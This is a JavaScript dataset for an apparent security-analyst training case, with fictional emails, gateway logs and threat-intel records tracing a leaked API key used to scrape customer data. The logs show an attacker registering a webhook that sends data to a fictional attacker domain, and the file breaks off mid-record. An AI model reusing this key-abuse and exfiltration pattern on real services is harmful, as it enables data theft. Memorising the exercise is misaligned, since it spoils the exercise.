/* ==========================================================================
   SENTINEL OS // Case 05 Dataset (INC-2026-05)
   "Leaked Credentials & Threat Actor Attribution" (Medium)
   Multi-host Logs (API-GW-02 & DEV-SRV-04), 1 Benign CI/CD Red Herring,
   Leaked API Key -> Code/Paste Search -> Threat Forum -> Secondary C2 & GeoIP
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS) {
    console.error('[case05.js] window.CTIOS is not loaded.');
    return;
  }

  /* ------------------------------------------------------------------------
     1. Mail Client Dataset (API Alert, Contractor Note, CI/CD Red Herring)
     ------------------------------------------------------------------------ */
  const emails = [
    {
      id: 'c3-mail-001',
      folder: 'Inbox',
      unread: true,
      escalated: true,
      fromName: 'API Gateway Monitoring',
      fromEmail: 'api-alerts@meridian-logistics.eu',
      to: 'soc-triage@meridian-logistics.eu',
      cc: 'platform-eng@meridian-logistics.eu',
      subject: '[ALERT] Anomalous Bulk Customer Export on API-GW-02 (11,400 records)',
      date: '2026-11-29 04:18 UTC',
      dateHeader: 'Sun, 29 Nov 2026 04:18:04 +0000',
      snippet: 'Automated DLP threshold exceeded on API-GW-02: 14.6 MB exported via production Bearer key from external IP...',
      body:
        'API Gateway Anomaly Alert — Severity: HIGH\n\n' +
        'Host: API-GW-02 (10.42.40.12)\n' +
        'Time Window: 04:12–04:16 UTC\n' +
        'Summary: A single production API key executed consecutive paginated exports against /v2/customers/export and /v2/invoices/export totaling 11,400 records (14.6 MB) from an unrecognized external IP (103.152.220.44).\n\n' +
        'Shortly after the export, the same key attempted to register an outbound webhook callback.\n\n' +
        'Please investigate API-GW-02 and DEV-SRV-04 logs to determine how the key was exposed, identify any threat actor behind the scrape, and confirm all related external infrastructure.',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from api-mon01.meridian-logistics.eu (10.42.40.5)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 5E21A904F1\n' +
        '        for <soc-triage@meridian-logistics.eu>; Sun, 29 Nov 2026 04:18:05 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=api-alerts@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <api-alerts@meridian-logistics.eu>\n' +
        'From: "API Gateway Monitoring" <api-alerts@meridian-logistics.eu>\n' +
        'To: soc-triage@meridian-logistics.eu\n' +
        'Cc: platform-eng@meridian-logistics.eu\n' +
        'Subject: [ALERT] Anomalous Bulk Customer Export on API-GW-02 (11,400 records)\n' +
        'Date: Sun, 29 Nov 2026 04:18:04 +0000\n' +
        'Message-ID: <20261129041804.88A1@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c3-mail-002',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'Tomasz Kowalski (Integration Contractor)',
      fromEmail: 't.kowalski@meridian-logistics.eu',
      to: 'soc-triage@meridian-logistics.eu',
      cc: 'platform-eng@meridian-logistics.eu',
      subject: 'Possible accidental public push — meridian-customs-sdk',
      date: '2026-11-29 06:05 UTC',
      dateHeader: 'Sun, 29 Nov 2026 06:05:19 +0000',
      snippet: 'Hi SOC, I was testing a small Python helper for meridian-customs-sdk from DEV-SRV-04 last night...',
      body:
        'Hi SOC Team,\n\n' +
        'I just saw the Slack ping about an API key alert on API-GW-02 and wanted to flag something right away.\n\n' +
        'Late yesterday evening I pushed a quick prototype repository called `meridian-customs-sdk` to my personal GitHub (`t-kowalski-dev`) so I could test a customs CSV parser. I deleted the repository about two hours later after realizing I may have left a staging `.env` file inside the initial commit.\n\n' +
        'Please check public code/paste indexes to see if anyone scraped the key before I deleted the repo. Sorry for the trouble!\n\n' +
        'Best,\n' +
        'Tomasz Kowalski\n' +
        'Integration Contractor, Meridian Logistics GmbH',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from mail-int02.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 7C41D203A8\n' +
        '        for <soc-triage@meridian-logistics.eu>; Sun, 29 Nov 2026 06:05:20 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=t.kowalski@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <t.kowalski@meridian-logistics.eu>\n' +
        'From: "Tomasz Kowalski" <t.kowalski@meridian-logistics.eu>\n' +
        'To: soc-triage@meridian-logistics.eu\n' +
        'Subject: Possible accidental public push — meridian-customs-sdk\n' +
        'Date: Sun, 29 Nov 2026 06:05:19 +0000\n' +
        'Message-ID: <20261129060519.12F0@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c3-mail-003',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'Platform Engineering',
      fromEmail: 'platform-eng@meridian-logistics.eu',
      to: 'soc-triage@meridian-logistics.eu',
      cc: '',
      subject: 'Notice: Automated CI/CD Smoke Tests on API-GW-02',
      date: '2026-11-28 19:20 UTC',
      dateHeader: 'Sat, 28 Nov 2026 19:20:00 +0000',
      snippet: 'FYI: Our automated QA runner (34.159.118.42 / svc-ci-deploy) runs hourly synthetic API checks on API-GW-02...',
      body:
        'Hi SOC,\n\n' +
        'Quick operational reminder for shift handoff: our automated CI/CD deploy and QA smoke-test bot runs continuously against API-GW-02.\n\n' +
        '- Authorized Service Account: svc-ci-deploy\n' +
        '- Source IP: 34.159.118.42 (gcp-ci-runner-eu01.meridian-logistics.eu, GCP europe-west3 Frankfurt)\n' +
        '- Token Prefix: ci_qa_health_9941\n' +
        '- Endpoints: /v2/health/sync, /v2/shipments/status\n\n' +
        'Traffic from 34.159.118.42 is expected and authorized.\n\n' +
        'Platform Engineering',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 2B11F882C4\n' +
        '        for <soc-triage@meridian-logistics.eu>; Sat, 28 Nov 2026 19:20:01 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=platform-eng@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <platform-eng@meridian-logistics.eu>\n' +
        'From: "Platform Engineering" <platform-eng@meridian-logistics.eu>\n' +
        'To: soc-triage@meridian-logistics.eu\n' +
        'Subject: Notice: Automated CI/CD Smoke Tests on API-GW-02\n' +
        'Date: Sat, 28 Nov 2026 19:20:00 +0000\n' +
        'Message-ID: <20261128192000.440B@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'c3-mail-004',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'Cloud Billing & FinOps',
      fromEmail: 'finops@meridian-logistics.eu',
      to: 'engineering@meridian-logistics.eu',
      cc: '',
      subject: 'Monthly Cloud Spend Digest — EU-Central Region',
      date: '2026-11-28 15:00 UTC',
      dateHeader: 'Sat, 28 Nov 2026 15:00:10 +0000',
      snippet: 'November GCP and Azure compute utilization remained within 2% of forecast...',
      body:
        'Hello Engineering,\n\n' +
        'November cloud compute and API egress spend across eu-central remained within 2% of budget. No action needed.\n\n' +
        'Meridian FinOps',
      attachments: [],
      rawSource:
        'Delivered-To: soc-triage@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 1A77C009D2\n' +
        '        for <engineering@meridian-logistics.eu>; Sat, 28 Nov 2026 15:00:11 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=finops@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <finops@meridian-logistics.eu>\n' +
        'From: "Cloud Billing & FinOps" <finops@meridian-logistics.eu>\n' +
        'To: engineering@meridian-logistics.eu\n' +
        'Subject: Monthly Cloud Spend Digest — EU-Central Region\n' +
        'Date: Sat, 28 Nov 2026 15:00:10 +0000\n' +
        'Message-ID: <20261128150010.90C2@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    }
  ];

  /* ------------------------------------------------------------------------
     2. SIEM / Cloud / EDR Telemetry Logs (42 Events across 2 Hosts)
        API-GW-02 & DEV-SRV-04 — Noise + 1 Benign CI/CD Red Herring + Chain
     ------------------------------------------------------------------------ */
  const logs = [
    {
      id: 'EVT-3001',
      timestamp: '2026-11-29 03:58:12.110',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'systemd',
      details: 'Started scheduled logrotate.service maintenance job',
      payload: { event_id: 'EVT-3001', host: 'DEV-SRV-04', process_name: 'systemd', pid: 1, unit: 'logrotate.service' }
    },
    {
      id: 'EVT-3002',
      timestamp: '2026-11-29 04:00:01.045',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'POST /v2/health/sync 200 src=34.159.118.42 token=ci_qa_health_9941 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3002', host: 'API-GW-02', src_ip: '34.159.118.42', src_hostname: 'gcp-ci-runner-eu01.meridian-logistics.eu', method: 'POST', path: '/v2/health/sync', status: 200, service_account: 'svc-ci-deploy', token_prefix: 'ci_qa_health_9941', bytes_sent: 1820 }
    },
    {
      id: 'EVT-3003',
      timestamp: '2026-11-29 04:00:03.229',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/shipments/status?batch=recent 200 src=34.159.118.42 user=svc-ci-deploy (12.4 KB)',
      payload: { event_id: 'EVT-3003', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'GET', path: '/v2/shipments/status?batch=recent', status: 200, service_account: 'svc-ci-deploy', bytes_sent: 12690 }
    },
    {
      id: 'EVT-3004',
      timestamp: '2026-11-29 04:01:18.404',
      host: 'DEV-SRV-04',
      eventType: 'DNS',
      source: 'dockerd',
      details: 'Query A registry-1.docker.io -> 54.198.86.24',
      payload: { event_id: 'EVT-3004', host: 'DEV-SRV-04', process_name: 'dockerd', query_name: 'registry-1.docker.io', resolved_ips: ['54.198.86.24'] }
    },
    {
      id: 'EVT-3005',
      timestamp: '2026-11-29 04:02:09.718',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/tracking/DE-88291 200 src=185.199.108.153 partner=nordicfreight.eu',
      payload: { event_id: 'EVT-3005', host: 'API-GW-02', src_ip: '185.199.108.153', method: 'GET', path: '/v2/tracking/DE-88291', status: 200, partner: 'nordicfreight.eu', bytes_sent: 2410 }
    },
    {
      id: 'EVT-3006',
      timestamp: '2026-11-29 04:03:40.002',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'node',
      details: 'Staging API worker healthcheck pid=4418 status=OK',
      payload: { event_id: 'EVT-3006', host: 'DEV-SRV-04', process_name: 'node', pid: 4418, command_line: 'node /srv/meridian/worker.js --env=staging' }
    },
    {
      id: 'EVT-3007',
      timestamp: '2026-11-29 04:04:15.881',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/health/live 200 src=10.42.40.5 (internal probe)',
      payload: { event_id: 'EVT-3007', host: 'API-GW-02', src_ip: '10.42.40.5', method: 'GET', path: '/v2/health/live', status: 200 }
    },
    {
      id: 'EVT-3008',
      timestamp: '2026-11-29 04:05:11.520',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'POST /v2/health/sync 200 src=34.159.118.42 token=ci_qa_health_9941 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3008', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'POST', path: '/v2/health/sync', status: 200, service_account: 'svc-ci-deploy', token_prefix: 'ci_qa_health_9941' }
    },
    {
      id: 'EVT-3009',
      timestamp: '2026-11-29 04:06:33.192',
      host: 'DEV-SRV-04',
      eventType: 'DNS',
      source: 'git',
      details: 'Query A github.com -> 140.82.121.4',
      payload: { event_id: 'EVT-3009', host: 'DEV-SRV-04', process_name: 'git', query_name: 'github.com', resolved_ips: ['140.82.121.4'] }
    },
    {
      id: 'EVT-3010',
      timestamp: '2026-11-29 04:06:35.608',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'git',
      details: 'Audit snapshot: prior push by t.kowalski repo=meridian-customs-sdk branch=main (.env included)',
      payload: {
        event_id: 'EVT-3010',
        event_type: 'GitAuditRecord',
        host: 'DEV-SRV-04',
        user: 't.kowalski',
        process_name: 'git',
        repo_name: 'meridian-customs-sdk',
        remote_url: 'https://github.com/t-kowalski-dev/meridian-customs-sdk.git',
        files_modified: ['README.md', 'customs_sync.py', '.env.example'],
        note: 'Repository later deleted by author; public mirror index may retain commit.'
      }
    },
    {
      id: 'EVT-3011',
      timestamp: '2026-11-29 04:08:19.004',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/rates/eu-freight 200 src=185.199.108.153 partner=nordicfreight.eu',
      payload: { event_id: 'EVT-3011', host: 'API-GW-02', src_ip: '185.199.108.153', method: 'GET', path: '/v2/rates/eu-freight', status: 200 }
    },
    {
      id: 'EVT-3012',
      timestamp: '2026-11-29 04:09:44.712',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'python3',
      details: 'Scheduled ETL cache warmup /srv/meridian/etl_cache.py',
      payload: { event_id: 'EVT-3012', host: 'DEV-SRV-04', process_name: 'python3', pid: 5112, command_line: 'python3 /srv/meridian/etl_cache.py --quiet' }
    },
    {
      id: 'EVT-3013',
      timestamp: '2026-11-29 04:10:02.319',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/shipments/status?batch=smoke 200 src=34.159.118.42 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3013', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'GET', path: '/v2/shipments/status?batch=smoke', status: 200, service_account: 'svc-ci-deploy' }
    },
    {
      id: 'EVT-3014',
      timestamp: '2026-11-29 04:11:10.451',
      host: 'DEV-SRV-04',
      eventType: 'DNS',
      source: 'systemd-timesyncd',
      details: 'Query A ntp.ubuntu.com -> 91.189.91.157',
      payload: { event_id: 'EVT-3014', host: 'DEV-SRV-04', process_name: 'systemd-timesyncd', query_name: 'ntp.ubuntu.com', resolved_ips: ['91.189.91.157'] }
    },
    // REAL INTRUSION BEGINS: Unauthorized use of leaked production API key from Singapore proxy
    {
      id: 'EVT-3015',
      timestamp: '2026-11-29 04:12:08.114',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/auth/whoami 200 src=103.152.220.44 api_key=sk_live_mrdn_94a8f2c1e7b03d56 ua=python-requests/2.31.0',
      payload: {
        event_id: 'EVT-3015',
        event_type: 'ApiAuthSuccess',
        timestamp_utc: '2026-11-29T04:12:08.114Z',
        host: 'API-GW-02',
        src_ip: '103.152.220.44',
        method: 'GET',
        path: '/v2/auth/whoami',
        status: 200,
        api_key: 'sk_live_mrdn_94a8f2c1e7b03d56',
        auth_header: 'Bearer sk_live_mrdn_94a8f2c1e7b03d56',
        key_owner: 'prod-customs-integration',
        user_agent: 'python-requests/2.31.0'
      }
    },
    {
      id: 'EVT-3016',
      timestamp: '2026-11-29 04:12:14.882',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/customers/export?page=1&limit=5000 200 src=103.152.220.44 api_key=sk_live_mrdn_94a8f2c1e7b03d56 (5.1 MB)',
      payload: {
        event_id: 'EVT-3016',
        event_type: 'ApiBulkExport',
        host: 'API-GW-02',
        src_ip: '103.152.220.44',
        method: 'GET',
        path: '/v2/customers/export?page=1&limit=5000',
        status: 200,
        api_key: 'sk_live_mrdn_94a8f2c1e7b03d56',
        records_returned: 5000,
        bytes_sent: 5347737,
        user_agent: 'python-requests/2.31.0'
      }
    },
    {
      id: 'EVT-3017',
      timestamp: '2026-11-29 04:12:41.003',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'prometheus-exporter',
      details: 'Metrics scrape completed (CPU 14%, Mem 48%)',
      payload: { event_id: 'EVT-3017', host: 'DEV-SRV-04', process_name: 'prometheus-exporter', pid: 1920 }
    },
    {
      id: 'EVT-3018',
      timestamp: '2026-11-29 04:13:02.517',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/customers/export?page=2&limit=5000 200 src=103.152.220.44 api_key=sk_live_mrdn_94a8f2c1e7b03d56 (4.8 MB)',
      payload: {
        event_id: 'EVT-3018',
        event_type: 'ApiBulkExport',
        host: 'API-GW-02',
        src_ip: '103.152.220.44',
        method: 'GET',
        path: '/v2/customers/export?page=2&limit=5000',
        status: 200,
        api_key: 'sk_live_mrdn_94a8f2c1e7b03d56',
        records_returned: 4400,
        bytes_sent: 5033164,
        user_agent: 'python-requests/2.31.0'
      }
    },
    {
      id: 'EVT-3019',
      timestamp: '2026-11-29 04:13:22.904',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/health/live 200 src=10.42.40.5 (internal probe)',
      payload: { event_id: 'EVT-3019', host: 'API-GW-02', src_ip: '10.42.40.5', method: 'GET', path: '/v2/health/live', status: 200 }
    },
    {
      id: 'EVT-3020',
      timestamp: '2026-11-29 04:13:49.338',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/invoices/export?quarter=Q4&limit=2000 200 src=103.152.220.44 api_key=sk_live_mrdn_94a8f2c1e7b03d56 (4.7 MB)',
      payload: {
        event_id: 'EVT-3020',
        event_type: 'ApiBulkExport',
        host: 'API-GW-02',
        src_ip: '103.152.220.44',
        method: 'GET',
        path: '/v2/invoices/export?quarter=Q4&limit=2000',
        status: 200,
        api_key: 'sk_live_mrdn_94a8f2c1e7b03d56',
        records_returned: 2000,
        bytes_sent: 4928307,
        user_agent: 'python-requests/2.31.0'
      }
    },
    {
      id: 'EVT-3021',
      timestamp: '2026-11-29 04:14:15.110',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'POST /v2/health/sync 200 src=34.159.118.42 token=ci_qa_health_9941 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3021', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'POST', path: '/v2/health/sync', status: 200, service_account: 'svc-ci-deploy', token_prefix: 'ci_qa_health_9941' }
    },
    {
      id: 'EVT-3022',
      timestamp: '2026-11-29 04:14:40.665',
      host: 'DEV-SRV-04',
      eventType: 'DNS',
      source: 'apt-daily',
      details: 'Query A security.ubuntu.com -> 91.189.91.81',
      payload: { event_id: 'EVT-3022', host: 'DEV-SRV-04', process_name: 'apt-daily', query_name: 'security.ubuntu.com', resolved_ips: ['91.189.91.81'] }
    },
    // Attacker attempts outbound webhook persistence / secondary drop test
    {
      id: 'EVT-3023',
      timestamp: '2026-11-29 04:15:18.210',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'POST /v2/webhooks/register 201 src=103.152.220.44 api_key=sk_live_mrdn_94a8f2c1e7b03d56 target=https://vault-sync-ro.net/hook/ingest',
      payload: {
        event_id: 'EVT-3023',
        event_type: 'WebhookRegistered',
        timestamp_utc: '2026-11-29T04:15:18.210Z',
        host: 'API-GW-02',
        src_ip: '103.152.220.44',
        method: 'POST',
        path: '/v2/webhooks/register',
        status: 201,
        api_key: 'sk_live_mrdn_94a8f2c1e7b03d56',
        callback_url: 'https://vault-sync-ro.net/hook/ingest',
        events_subscribed: ['invoice.created', 'customer.updated']
      }
    },
    {
      id: 'EVT-3024',
      timestamp: '2026-11-29 04:15:19.012',
      host: 'API-GW-02',
      eventType: 'DNS',
      source: 'webhook-dispatcher',
      details: 'Query A vault-sync-ro.net -> 185.174.136.92',
      payload: {
        event_id: 'EVT-3024',
        event_type: 'DnsQuery',
        host: 'API-GW-02',
        process_name: 'webhook-dispatcher',
        query_name: 'vault-sync-ro.net',
        query_type: 'A',
        resolved_ips: ['185.174.136.92']
      }
    },
    {
      id: 'EVT-3025',
      timestamp: '2026-11-29 04:15:19.488',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'webhook-dispatcher',
      details: 'TCP 10.42.40.12:49218 -> 185.174.136.92:443 (POST /hook/ingest verification ping, 200 OK)',
      payload: {
        event_id: 'EVT-3025',
        event_type: 'WebhookDispatch',
        host: 'API-GW-02',
        src_ip: '10.42.40.12',
        dst_ip: '185.174.136.92',
        dst_port: 443,
        dst_hostname: 'vault-sync-ro.net',
        http_status: 200,
        bytes_sent: 1420
      }
    },
    {
      id: 'EVT-3026',
      timestamp: '2026-11-29 04:16:04.119',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'postgres',
      details: 'Autovacuum completed on staging_customs_cache',
      payload: { event_id: 'EVT-3026', host: 'DEV-SRV-04', process_name: 'postgres', pid: 2410 }
    },
    {
      id: 'EVT-3027',
      timestamp: '2026-11-29 04:16:51.773',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/tracking/DE-88304 200 src=185.199.108.153 partner=nordicfreight.eu',
      payload: { event_id: 'EVT-3027', host: 'API-GW-02', src_ip: '185.199.108.153', method: 'GET', path: '/v2/tracking/DE-88304', status: 200 }
    },
    {
      id: 'EVT-3028',
      timestamp: '2026-11-29 04:17:30.008',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/health/live 200 src=10.42.40.5 (internal probe)',
      payload: { event_id: 'EVT-3028', host: 'API-GW-02', src_ip: '10.42.40.5', method: 'GET', path: '/v2/health/live', status: 200 }
    },
    {
      id: 'EVT-3029',
      timestamp: '2026-11-29 04:18:04.220',
      host: 'API-GW-02',
      eventType: 'Process',
      source: 'dlp-monitor',
      details: 'Triggered HIGH alert: 14.6 MB customer/invoice export threshold exceeded for prod-customs-integration',
      payload: { event_id: 'EVT-3029', host: 'API-GW-02', process_name: 'dlp-monitor', alert_id: 'DLP-8812', total_bytes: 15309208, total_records: 11400 }
    },
    {
      id: 'EVT-3030',
      timestamp: '2026-11-29 04:19:12.605',
      host: 'DEV-SRV-04',
      eventType: 'Network',
      source: 'fluent-bit',
      details: 'TCP 10.42.40.28:51204 -> 10.42.0.25:9200 (SIEM log batch forward, 34 KB)',
      payload: { event_id: 'EVT-3030', host: 'DEV-SRV-04', process_name: 'fluent-bit', dst_ip: '10.42.0.25', dst_port: 9200 }
    },
    {
      id: 'EVT-3031',
      timestamp: '2026-11-29 04:20:01.089',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'POST /v2/health/sync 200 src=34.159.118.42 token=ci_qa_health_9941 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3031', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'POST', path: '/v2/health/sync', status: 200, service_account: 'svc-ci-deploy' }
    },
    {
      id: 'EVT-3032',
      timestamp: '2026-11-29 04:21:14.442',
      host: 'DEV-SRV-04',
      eventType: 'DNS',
      source: 'node',
      details: 'Query A registry.npmjs.org -> 104.16.27.34',
      payload: { event_id: 'EVT-3032', host: 'DEV-SRV-04', process_name: 'node', query_name: 'registry.npmjs.org', resolved_ips: ['104.16.27.34'] }
    },
    {
      id: 'EVT-3033',
      timestamp: '2026-11-29 04:22:08.911',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/manifests/eu-north 200 src=185.199.108.153 partner=nordicfreight.eu',
      payload: { event_id: 'EVT-3033', host: 'API-GW-02', src_ip: '185.199.108.153', method: 'GET', path: '/v2/manifests/eu-north', status: 200 }
    },
    {
      id: 'EVT-3034',
      timestamp: '2026-11-29 04:23:44.310',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'sshd',
      details: 'Accepted publickey for deploy-bot from 10.42.30.14 port 54012',
      payload: { event_id: 'EVT-3034', host: 'DEV-SRV-04', process_name: 'sshd', user: 'deploy-bot', src_ip: '10.42.30.14' }
    },
    {
      id: 'EVT-3035',
      timestamp: '2026-11-29 04:24:19.005',
      host: 'API-GW-02',
      eventType: 'DNS',
      source: 'envoy-proxy',
      details: 'Query A status.meridian-logistics.eu -> 10.42.0.10',
      payload: { event_id: 'EVT-3035', host: 'API-GW-02', process_name: 'envoy-proxy', query_name: 'status.meridian-logistics.eu', resolved_ips: ['10.42.0.10'] }
    },
    {
      id: 'EVT-3036',
      timestamp: '2026-11-29 04:25:01.148',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/shipments/status?batch=recent 200 src=34.159.118.42 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3036', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'GET', path: '/v2/shipments/status?batch=recent', status: 200, service_account: 'svc-ci-deploy' }
    },
    {
      id: 'EVT-3037',
      timestamp: '2026-11-29 04:26:38.522',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'dockerd',
      details: 'Container healthcheck healthy (redis-staging, api-mock)',
      payload: { event_id: 'EVT-3037', host: 'DEV-SRV-04', process_name: 'dockerd', pid: 1412 }
    },
    {
      id: 'EVT-3038',
      timestamp: '2026-11-29 04:27:55.104',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/health/live 200 src=10.42.40.5 (internal probe)',
      payload: { event_id: 'EVT-3038', host: 'API-GW-02', src_ip: '10.42.40.5', method: 'GET', path: '/v2/health/live', status: 200 }
    },
    {
      id: 'EVT-3039',
      timestamp: '2026-11-29 04:29:10.880',
      host: 'DEV-SRV-04',
      eventType: 'Network',
      source: 'python3',
      details: 'TCP 10.42.40.28:51412 -> 10.42.40.12:443 (Staging integration check)',
      payload: { event_id: 'EVT-3039', host: 'DEV-SRV-04', process_name: 'python3', dst_ip: '10.42.40.12', dst_port: 443 }
    },
    {
      id: 'EVT-3040',
      timestamp: '2026-11-29 04:30:02.011',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'POST /v2/health/sync 200 src=34.159.118.42 token=ci_qa_health_9941 user=svc-ci-deploy',
      payload: { event_id: 'EVT-3040', host: 'API-GW-02', src_ip: '34.159.118.42', method: 'POST', path: '/v2/health/sync', status: 200, service_account: 'svc-ci-deploy' }
    },
    {
      id: 'EVT-3041',
      timestamp: '2026-11-29 04:31:45.619',
      host: 'DEV-SRV-04',
      eventType: 'Process',
      source: 'cron',
      details: 'Executed /etc/cron.hourly/clean-tmp',
      payload: { event_id: 'EVT-3041', host: 'DEV-SRV-04', process_name: 'cron', pid: 6210 }
    },
    {
      id: 'EVT-3042',
      timestamp: '2026-11-29 04:33:12.400',
      host: 'API-GW-02',
      eventType: 'Network',
      source: 'envoy-proxy',
      details: 'GET /v2/tracking/DE-88319 200 src=185.199.108.153 partner=nordicfreight.eu',
      payload: { event_id: 'EVT-3042', host: 'API-GW-02', src_ip: '185.199.108.153', method: 'GET', path: '/v2/tracking/DE-88319', status: 200 }
    }
  ];

  /* ------------------------------------------------------------------------
     3. OSINT Intelligence Records (VT, WHOIS, Shodan, DNS, GeoIP,
        Code/Paste Search, and Threat Forum)
     ------------------------------------------------------------------------ */
  const virustotal = {
    '103.152.220.44': {
      indicator: '103.152.220.44',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 16,
      totalEngines: 94,
      label: 'Automated API Scraper / Leaked-Key Abuse Proxy',
      metadata: {
        'ASN': 'AS138915 (Kaopu Cloud HK / Singapore VPS)',
        'Country': 'SG (Singapore)',
        'Associated Actor': 'k0r_v3x (BreachRelay)',
        'Last Analysis': '2026-11-29 05:20:00 UTC'
      },
      tags: ['api-abuse', 'github-scraper', 'proxy-vps', 'malicious'],
      vendors: [
        { engine: 'AbuseIPDB', result: 'Malicious (Confidence 92%)' },
        { engine: 'CrowdSec', result: 'Malicious (API Scraping)' },
        { engine: 'ESET', result: 'Malicious' },
        { engine: 'GreyNoise', result: 'Malicious' }
      ]
    },
    'vault-sync-ro.net': {
      indicator: 'vault-sync-ro.net',
      type: 'Domain',
      verdict: 'malicious',
      detections: 18,
      totalEngines: 94,
      label: 'Threat Actor Data Exfiltration & Webhook Drop Server',
      metadata: {
        'Resolved IP': '185.174.136.92',
        'Registrar': 'Erannet International Inc.',
        'Creation Date': '2026-11-22 (7 days ago)',
        'Categories': 'exfiltration, command-and-control'
      },
      tags: ['exfil-drop', 'webhook-sink', 'newly-registered', 'k0r_v3x-infra'],
      vendors: [
        { engine: 'BitDefender', result: 'Malicious' },
        { engine: 'ESET', result: 'Malicious' },
        { engine: 'Fortinet', result: 'Command and Control' },
        { engine: 'Sophos', result: 'Malicious' }
      ]
    },
    '185.174.136.92': {
